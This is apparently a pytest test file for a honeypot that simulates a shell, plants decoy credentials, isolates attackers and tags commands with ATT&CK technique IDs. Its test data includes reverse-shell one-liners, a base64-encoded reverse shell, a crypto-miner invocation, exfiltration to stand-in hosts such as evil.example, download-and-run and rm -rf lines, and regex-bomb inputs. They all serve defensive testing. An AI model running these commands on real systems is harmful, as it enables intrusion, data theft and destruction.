"""The promises: nothing seen is ever contradicted, and nothing real is ever touched."""
import asyncio
import json
import random
import re
import socket
import subprocess
import time

import pytest

from honeyshift import attack
from honeyshift.match import compile_pattern
from honeyshift.shell import Shell
from honeyshift.world import World


class Box:
    def __init__(self, seed=1, user="root", world=None, answers=()):
        self.w = world or World("t", seed=seed)
        self.events, self.buf, answers = [], [], iter(answers)

        async def ask(prompt):
            return next(answers, None)

        self.sh = Shell(self.w, lambda k, t=(), **d: self.events.append((k, tuple(t), d)), user, ask, self.buf.append, 0)

    def __call__(self, line):
        self.buf.clear()
        asyncio.run(self.sh.run_line(line))
        return "".join(self.buf)

    def kinds(self, kind):
        return [d for k, _, d in self.events if k == kind]


def looks(net):
    """Ways of looking at the network that must keep giving the same answer."""
    return [
        "ls -la /", "ls -la ~", "ls ~", "ls /opt/app", "ls -la /opt/app", "ls -R /srv", "ls -la /var/backups",
        "find / -name '*.pem'", "find / -name '.env*' 2>/dev/null", "find /home -name id_rsa", "find /opt -type f",
        "find / -name '*.sql'", "find / -iname '*PASS*'", "find /var -type d", "grep -rn password /opt",
        "grep -ri passwd /", "grep -r 'secret\\|token' /var", "grep -rE 'api_?key' /etc", "grep -r DB_PASSWORD /",
        "grep -rl 'PRIVATE KEY' /", "cat ~/.aws/credentials", "cat /opt/app/.env", "cat /var/www/html/.env",
        "cat ~/.ssh/id_rsa", "cat /etc/passwd", "cat /etc/hosts", "cat ~/.bash_history", "cat /var/www/html/wp-config.php",
        "curl -s http://localhost/.env", "curl -s http://localhost/backup.sql",
        f"nmap {net}.0/24", f"nmap -sn {net}.0/24", f"nmap -p 3306 {net}.0/24", f"nmap -p 6379,5432 {net}.0/25",
        f"nmap -p 445 {net}.100-200", f"nmap -p- {net}.1", f"nmap -sV -p 22,80,9200 {net}.0/24",
        f"nmap -p 27017 {net}.10-60", f"nc -zv {net}.20 3306", f"nc -zv {net}.77 6379", f"ping -c 1 {net}.33",
        f"for i in {{1..40}}; do ping -c 1 {net}.$i; done", f"curl -s http://{net}.55:8080/", "ping -c1 db01",
        "ls /etc/app", "ls /usr/local", "cat /home/*/.bashrc",
    ]


@pytest.mark.parametrize("seed", range(40))
def test_nothing_seen_is_ever_contradicted(seed):
    box, rng, seen = Box(seed), random.Random(seed), {}
    lines = looks(box.w.net)
    for step in range(110):
        if step == 80 and seed % 2:
            box("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1")
            assert box.w.isolated
        if step % 25 == 24:  # the promise also has to survive a restart
            box = Box(world=World.load(box.w.dump()))
        line = rng.choice(lines)
        out = re.sub(r"(Starting Nmap.*|scanned in .*)", "", box(line))
        if box.w.isolated and line.startswith("curl"):
            continue
        assert seen.setdefault(line, out) == out, f"{line!r} changed its answer"


def test_scan_makes_matching_host_appear():
    box = Box()
    assert not any(6379 in h.ports for h in box.w.hosts.values())
    out = box(f"nmap -p 6379 {box.w.net}.0/24")
    assert "6379/tcp" in out and "open" in out
    assert box.kinds("morph")[0]["because"] == "a scan for port 6379"


def test_later_scan_opens_unseen_port_when_every_address_is_known():
    box = Box()
    box(f"nmap -p 6379 {box.w.net}.0/24")
    hosts = set(box.w.hosts)
    assert "open" in box(f"nmap -p 9200 {box.w.net}.0/24")
    assert set(box.w.hosts) == hosts
    assert box.kinds("morph")[-1]["action"] == "port opened"


@pytest.mark.parametrize("line, expect", [
    ("cat ~/.aws/credentials", "aws_secret_access_key"),
    ("grep -rn api_key /opt", "api_key="),
    ("grep -r DB_PASSWD /", "DB_PASSWD="),
    ("find / -name '*.pem'", ".pem"),
    ("cat ~/.ssh/id_rsa", "BEGIN OPENSSH PRIVATE KEY"),
    ("cat /opt/app/.env", "DB_PASSWORD="),
])
def test_hunting_plants_what_was_asked_for(line, expect):
    a, b = Box(1), Box(2)
    assert expect in a(line) and expect in b(line)
    assert a.w.tokens[0]["secret"] != b.w.tokens[0]["secret"]


def test_nothing_is_planted_in_a_folder_already_listed():
    box = Box()
    box("ls -la ~")
    assert "No such file" in box("cat ~/.aws/credentials")
    box = Box()
    box("ls ~")  # hidden files were not shown, so one may still turn up
    assert "aws_secret_access_key" in box("cat ~/.aws/credentials")


def test_planted_password_opens_the_next_machine():
    box = Box()
    box("cat /opt/app/.env")
    t = box.w.tokens[0]
    box = Box(world=box.w, answers=["wrong", t["secret"]])
    assert "Welcome" in box(f"ssh {t['user']}@{t['target']}")
    assert box("whoami; hostname").split() == [t["user"], "db01"]
    assert box.kinds("honeytoken used")
    box("exit")
    assert box("hostname").strip() == "web01"


def test_planted_key_opens_the_next_machine():
    box = Box()
    box("cat ~/.ssh/id_rsa > /tmp/k; chmod 600 /tmp/k")
    t = box.w.tokens[0]
    assert box(f"ssh -i /tmp/k {t['user']}@{t['target']} hostname").strip() == "db01"
    assert "denied" in box(f"ssh -i /tmp/k nobody@{t['target']} hostname")


@pytest.mark.parametrize("line", [
    "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", "nc -e /bin/sh 203.0.113.5 4444",
    "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xLjIuMy40LzQ0NDQgMD4mMQ== | base64 -d | bash",
    "./xmrig -o stratum+tcp://pool.example:3333", "curl -F f=@/etc/passwd http://evil.example/up",
    "tar cz /opt | nc 203.0.113.5 9000", "scp /etc/passwd x@203.0.113.5:/tmp",
])
def test_hostile_commands_isolate(line):
    box = Box()
    box("cat /opt/app/.env")
    t = box.w.tokens[0]
    before = box(f"nmap -p 22 {t['target']}").splitlines()[1:-1]
    box(line)
    assert box.w.isolated, line
    assert box(f"nmap -p 22 {t['target']}").splitlines()[1:-1] == before  # still looks alive
    hosts, tokens = len(box.w.hosts), len(box.w.tokens)
    box = Box(world=box.w, answers=[t["secret"]] * 3)
    assert "Connection closed" in box(f"ssh {t['user']}@{t['target']}")  # but leads nowhere
    box(f"nmap -p 9200 {box.w.net}.0/24")
    box("cat ~/.aws/credentials")
    assert (len(box.w.hosts), len(box.w.tokens)) == (hosts, tokens)


@pytest.mark.parametrize("line", ["cat /etc/os-release", "tar cf /tmp/x /opt", "curl http://evil.example/x.sh",
                                  "nc -zv 203.0.113.5 80", "echo hi > /tmp/a"])
def test_ordinary_commands_do_not_isolate(line):
    box = Box()
    box(line)
    assert not box.w.isolated


def test_shell_never_touches_the_real_machine(monkeypatch, tmp_path):
    box = Box()
    loop = asyncio.new_event_loop()

    def forbidden(*a, **k):
        raise AssertionError("the shell tried to leave the simulation")

    for owner, name in ((subprocess, "Popen"), (socket.socket, "connect"), (socket, "getaddrinfo"), ("builtins", "open")):
        if isinstance(owner, str):
            monkeypatch.setattr(f"{owner}.{name}", forbidden)
        else:
            monkeypatch.setattr(owner, name, forbidden)
    for line in [*looks(box.w.net), "wget http://evil.example/a.sh -O /tmp/a.sh; chmod +x /tmp/a.sh; /tmp/a.sh",
                 "python3 -c 'import os; os.system(\"id\")'", "sudo rm -rf /opt", "ssh a@evil.example", "ping evil.example",
                 "mysql -h db01 -u root -px", "crontab -l; ps aux; ss -tlnp; w; last; df -h; free -m"]:
        loop.run_until_complete(box.sh.run_line(line))
    loop.close()
    monkeypatch.undo()


@pytest.mark.parametrize("line, out", [
    ("echo a b | tr a z", "z b\n"), ("echo $((1", None), ("for i in 1 2 3; do echo -n $i; done", "123"),
    ("false && echo no || echo yes", "yes\n"), ("echo '$HOME' \"$HOME\"", "$HOME /root\n"),
    ("cat /nope 2>/dev/null; echo $?", "1\n"), ("echo $(echo hi | wc -c)", "3\n"), ("printf 'a\\nb\\n' | head -n1", "a\n"),
    ("echo x > /tmp/f; echo y >> /tmp/f; cat /tmp/f", "x\ny\n"), ("cd /tmp && pwd", "/tmp\n"),
    ("cat /etc/passwd | grep root | cut -d: -f1", "root\n"), ("(echo a; echo b) | wc -l", "2\n"),
    ("echo 10.1.2.3 | cut -d. -f1-3", "10.1.2\n"), ("echo a:b:c:d | cut -d: -f1,3-", "a:c:d\n"), ("echo a | cut -f -", "a\n"),
    ("nosuchthing", "-bash: nosuchthing: command not found\n"), ("echo {1..3}", "1 2 3\n"), ("", ""),
    ("echo 'a b' | awk '{print $2}'", "b\n"), ("ls /etc/host*", "/etc/hostname\n/etc/hosts\n"),
    ("grep -c . /etc/hostname 2>&1", "1\n"), ("echo hi | xargs echo", "hi\n"), ("echo 'echo ok' | sh", "ok\n"),
    ("sudo -u root whoami", "root\n"), ("echo a > /tmp/q; rm /tmp/q; ls /tmp/q; echo b > /tmp/q; cat /tmp/q",
                                        "ls: cannot access '/tmp/q': No such file or directory\nb\n"),
])
def test_shell_syntax(line, out):
    got = Box()(line)
    assert out is None or got == out


def test_file_times_are_not_all_alike():
    times = {n.mtime % 86400 for n in Box().w.hosts.popitem()[1].files.values()}
    assert len(times) > 20


def test_ordinary_user_cannot_read_root_files():
    box = Box(user=World("t", seed=1).svc)
    assert "Permission denied" in box("cat /etc/shadow")
    assert "Permission denied" in box("ls /root")
    assert "root:" in box("sudo cat /etc/shadow")
    assert box("whoami").strip() != "root"


@pytest.mark.parametrize("line", [
    "for a in {1..4000}; do for b in {1..4000}; do echo $a$b; done; done", "echo {1..999999}", "seq 1 9999999",
    "$(" * 500, "(" * 3000, "echo " + "{a,b}" * 60, "f=x; " + "f=$f$f$f$f; " * 200 + "echo $f", "'" * 7999,
    "for i in {1..2000}; do cat /etc/passwd /etc/passwd /etc/passwd; done",
    "grep -E '(a+)+$' /tmp/evil", "grep -E '(a|a)*b' /tmp/evil", "find / -name '" + "*a" * 90 + "b'",
    "echo a > /tmp/r; for i in {1..60}; do cat /tmp/r /tmp/r > /tmp/s; cat /tmp/s > /tmp/r; done; cat /tmp/r",
])
def test_abusive_lines_finish_quickly(line):
    box = Box()
    box("echo " + "a" * 5000 + " > /tmp/evil")
    start = time.perf_counter()
    box(line)
    assert time.perf_counter() - start < 5
    assert len(box.w.dump()) < 3_000_000


def test_random_input_never_crashes():
    rng = random.Random(7)
    parts = ["ls", "cat", "|", ">", "<", "&&", ";", "$(", ")", "`", "'", '"', "$x", "for", "in", "do", "done", "/tmp/a", "-la",
             "nmap", "ssh", "curl", "-p", "grep", "find", "-name", "*", "{1..3}", "\\", "sudo", "su", "-c", "bash", "\x00", "é", "nc",
             "head", "-n", "seq", "cut", "awk", "sed", "tar", "cp", "mv", "rm", "chmod", "base64", "-d", "test", "ping", "wget", "scp",
             "a:b", "10.1.1.1", "mysql", "-h", "date", "+%", "printf", "tr", "sleep", "xargs", "crontab", "kill", "-", "99999999999"]
    for n in range(4000):
        if n % 200 == 0:
            box = Box(n)
        box(" ".join(rng.choices(parts, k=rng.randint(1, 9))))


def test_patterns():
    assert compile_pattern("pass.*=")("password = x")
    assert compile_pattern("a\\|b")("xb") and not compile_pattern("a|b")("xb")
    assert compile_pattern("a|b", extended=True)("xb")
    assert compile_pattern("^foo$")("foo") and not compile_pattern("^foo$")("foox")
    assert compile_pattern("PASS", icase=True)("my password")
    assert compile_pattern("[0-9]")("a1") and compile_pattern("a.c", fixed=True)("a.c")
    assert not compile_pattern("a.c", fixed=True)("abc")


@pytest.mark.parametrize("line, technique", [
    ("whoami", "T1033"), ("cat /etc/shadow", "T1003.008"), ("nmap -p 22 10.0.0.0/24", "T1046"), ("nmap -sn 10.0.0.0/24", "T1018"),
    ("find / -perm -4000", "T1548.001"), ("wget http://x/y", "T1105"), ("history -c", "T1070.003"),
    ("echo k >> ~/.ssh/authorized_keys", "T1098.004"), ("cat ~/.aws/credentials", "T1552.001"), ("sudo -l", "T1548.003"),
])
def test_techniques(line, technique):
    found = attack.techniques(line)
    assert technique in found and all(t in attack.TECHNIQUES for t in found)


def test_every_rule_names_a_known_technique():
    assert {t for t, _ in attack._RULES} <= set(attack.TECHNIQUES)
    json.dumps(attack.TECHNIQUES)
